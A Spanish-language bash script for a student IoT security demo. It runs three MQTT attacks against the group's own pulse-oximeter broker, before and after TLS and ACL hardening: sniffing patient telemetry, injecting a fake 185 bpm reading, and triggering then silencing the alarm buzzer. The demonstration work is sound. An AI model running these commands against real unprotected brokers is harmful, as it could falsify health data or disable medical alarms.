#!/usr/bin/env bash
# ============================================================================
#  GUION DEL DEMO DE SEGURIDAD  --  mismos tres ataques, antes y despues
#
#  Este es el script que corres EN VIVO frente al docente. Ejecuta los mismos
#  tres ataques contra el broker y lo unico que cambia entre las dos corridas
#  es la configuracion del broker y la bandera USAR_TLS del firmware.
#  Que el ataque sea identico y el resultado opuesto es precisamente lo que
#  pide la rubrica: "mostrar el comportamiento del sistema antes y despues de
#  aplicar la proteccion".
#
#  USO:
#     ./atacante.sh antes                      # contra 1883 sin cifrar
#     ./atacante.sh despues 192.168.1.50       # contra 8883 con TLS+ACL
#
#  Las claves salen de infra/.env, no hay que escribirlas a mano.
#
#  REQUISITO: mosquitto-clients
#     sudo apt install mosquitto-clients       (Debian/Ubuntu)
#     brew install mosquitto                   (macOS)
# ============================================================================
set -uo pipefail
cd "$(dirname "$0")"
[[ -f .env ]] && { set -a; source ./.env; set +a; }

MODO="${1:-}"
HOST="${2:-localhost}"
GRUPO="grupo05"
DEV="oximetro01"
BASE="usc/iot/proyecto/${GRUPO}/esp32/${DEV}"

if [[ "$MODO" != "antes" && "$MODO" != "despues" ]]; then
  echo "Uso: $0 antes|despues [host]"
  exit 1
fi

# Permite correr tanto con mosquitto-clients instalado en el host como usando
# los binarios dentro del contenedor ox-mosquitto (util en Windows/Docker).
if command -v mosquitto_pub >/dev/null 2>&1 && command -v mosquitto_sub >/dev/null 2>&1; then
  MQTT_SUB=(mosquitto_sub)
  MQTT_PUB=(mosquitto_pub)
  CA_PATH="$(pwd)/mosquitto/certs/ca.crt"
else
  MQTT_SUB=(docker exec ox-mosquitto mosquitto_sub)
  MQTT_PUB=(docker exec ox-mosquitto mosquitto_pub)
  HOST="localhost"
  CA_PATH="/mosquitto/certs/ca.crt"
fi

if [[ "$MODO" == "antes" ]]; then
  PUERTO=1883
  CONEX=(-h "$HOST" -p "$PUERTO")
  TITULO="ANTES  --  broker en claro, sin autenticacion, sin ACL"
else
  PUERTO=8883
  CONEX=(-h "$HOST" -p "$PUERTO" --cafile "$CA_PATH" -u atacante -P "${MQTT_PASS_ATACANTE:-clave_del_atacante}")
  TITULO="DESPUES  --  TLS + autenticacion + ACL de minimo privilegio"
fi

linea() { printf '%s\n' "------------------------------------------------------------------"; }
titulo() { echo; linea; echo "  $1"; linea; }

echo
echo "=================================================================="
echo "  $TITULO"
echo "  destino: ${HOST}:${PUERTO}"
echo "=================================================================="

# ---------------------------------------------------------------------------
titulo "ATAQUE 1 -- Fuga de informacion (STRIDE: Information Disclosure)
          Escucho los signos vitales del paciente sin autorizacion."
echo "Capturando 8 segundos de telemetria..."
echo
timeout 8 "${MQTT_SUB[@]}" "${CONEX[@]}" -t "${BASE}/telemetria" -v 2>&1 | head -12
RES=$?
echo
if [[ "$MODO" == "antes" ]]; then
  echo ">> RESULTADO: datos de salud legibles por cualquiera en la red."
  echo ">> En paralelo, muestra Wireshark con el filtro:  tcp.port==1883"
  echo "   Boton derecho > Follow > TCP Stream: el JSON aparece en texto claro."
else
  echo ">> RESULTADO ESPERADO: 0 mensajes. El ACL no le da permiso de lectura"
  echo "   al usuario 'atacante', asi que la suscripcion no recibe nada."
  echo ">> En Wireshark con el filtro  tcp.port==8883  solo se ven registros"
  echo "   'Application Data' cifrados: ni el topic ni el payload son legibles."
fi

# ---------------------------------------------------------------------------
titulo "ATAQUE 2 -- Suplantacion (STRIDE: Spoofing / Tampering)
          Inyecto una taquicardia falsa de 185 lpm en el dashboard."
TS=$(date +%s)
FALSO="{\"ts\":${TS},\"bpm\":185.0,\"sqi\":95,\"dedo\":true,\"anomalia\":false,\"z\":0.0,\"grupo\":\"${GRUPO}\",\"dev\":\"${DEV}\",\"regla\":\"ninguna\"}"
echo "Publicando: $FALSO"
echo
"${MQTT_PUB[@]}" "${CONEX[@]}" -t "${BASE}/telemetria" -m "$FALSO" -q 1 2>&1
CODIGO=$?
echo "Codigo de salida de mosquitto_pub: $CODIGO"
echo
if [[ "$MODO" == "antes" ]]; then
  echo ">> RESULTADO: mira Grafana. El dato falso ya esta en InfluxDB y el"
  echo "   panel de BPM marca 185 lpm. Un atacante puede fabricar una"
  echo "   emergencia clinica que no existe, o esconder una que si."
else
  echo ">> RESULTADO ESPERADO: el broker acepta la CONEXION (las credenciales"
  echo "   son validas) pero DESCARTA la publicacion porque el ACL no le da"
  echo "   permiso de escritura. Grafana no se mueve."
  echo ">> Este es el punto fino de la sustentacion: autenticar no es"
  echo "   autorizar. Muestra el log del broker, dice 'ACL denying access'."
fi

# ---------------------------------------------------------------------------
titulo "ATAQUE 3 -- Control no autorizado del actuador
          (STRIDE: Tampering / Elevation of Privilege)
          Hago sonar el buzzer del dispositivo medico de forma remota."
echo "Publicando en ${BASE}/buzzer/control ..."
echo
"${MQTT_PUB[@]}" "${CONEX[@]}" -t "${BASE}/buzzer/control" -m '{"modo":"prueba"}' -q 1 2>&1
CODIGO=$?
echo "Codigo de salida: $CODIGO"
sleep 2
"${MQTT_PUB[@]}" "${CONEX[@]}" -t "${BASE}/buzzer/control" -m '{"modo":"silencio"}' -q 1 2>&1
echo
if [[ "$MODO" == "antes" ]]; then
  echo ">> RESULTADO: el buzzer suena y luego queda SILENCIADO. Un atacante"
  echo "   acaba de desactivar la alarma de un equipo de monitoreo: es el"
  echo "   peor caso, porque el fallo es silencioso."
else
  echo ">> RESULTADO ESPERADO: el buzzer no se mueve. Solo el usuario"
  echo "   'dashboard' tiene permiso de escritura en buzzer/control."
fi

# ---------------------------------------------------------------------------
titulo "RESUMEN"
if [[ "$MODO" == "antes" ]]; then
  cat <<'TXT'
  3 de 3 ataques exitosos.
  Activos comprometidos: confidencialidad del dato de salud, integridad de
  la telemetria y disponibilidad de la alarma.

  Ahora:  Ctrl+C al broker inseguro
          cambia MOSQUITTO_CONF=mosquitto-segura.conf en .env
          ./levantar.sh --certificados <IP> && ./levantar.sh --usuarios
          docker compose up -d --force-recreate mosquitto
          cambia USAR_TLS a 1 en firmware/src/config.h, recompila y graba
          ./atacante.sh despues <IP-del-PC>
TXT
else
  cat <<'TXT'
  0 de 3 ataques exitosos.
    Ataque 1 bloqueado por  TLS (confidencialidad) + ACL de lectura
    Ataque 2 bloqueado por  ACL de escritura
    Ataque 3 bloqueado por  ACL de escritura
  Y el dispositivo legitimo sigue publicando con normalidad: la mitigacion
  no rompio la funcionalidad. Muestralo en Grafana en la misma pantalla.

  Prueba de cierre: pon una clave equivocada en config.h y graba. El Monitor
  Serie mostrara "MQTT: fallo, estado=5" (no autorizado): la autenticacion
  tambien protege contra un dispositivo clonado.
TXT
fi
echo
